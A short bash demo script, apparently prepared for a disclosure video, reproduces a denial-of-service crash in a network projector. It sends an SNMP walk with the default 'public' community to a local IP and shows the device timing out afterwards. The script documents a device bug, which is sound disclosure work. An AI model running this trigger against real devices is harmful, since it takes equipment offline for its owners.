#!/bin/bash

# -- Configuration --
TARGET_IP="192.168.41.64"

# Function to print a command like a prompt and run it
run_cmd() {
    echo ""
    echo -e "\033[1;36m$ $1\033[0m" # Prints command in Cyan color
    sleep 1 # Short pause for video readability
    eval $1
}

# Function to print comments visibly
print_comment() {
    echo ""
    echo -e "\033[1;33m$1\033[0m" # Prints comments in Yellow color
    sleep 0.5
}

# --- CLEAR SCREEN FOR CLEAN VIDEO START ---
clear

# 1. Initial State
print_comment "# Testing SNMP"
print_comment "# Projector is online"

# Run ping (Count 3)
#run_cmd "ping -c 3 $TARGET_IP"
run_cmd "curl --connect-timeout 5 http://$TARGET_IP"

sleep 1

# 2. The Trigger
# We run snmpwalk. 
run_cmd "snmpwalk -v1 -c public $TARGET_IP"

sleep 2

# 3. The Crash
print_comment "# Projector Crashes as seen by Timeout"
#print_comment "# Trying ping again"

# Run ping again (Count 3, with a wait timeout of 1 second per packet so it doesn't hang forever)
#run_cmd "ping -c 3 -W 1 $TARGET_IP"

# 4. Verification
# Connect timeout set to 5 seconds so the video doesn't stall
run_cmd "curl --connect-timeout 5 http://$TARGET_IP"

echo ""
print_comment "# Demo Complete"

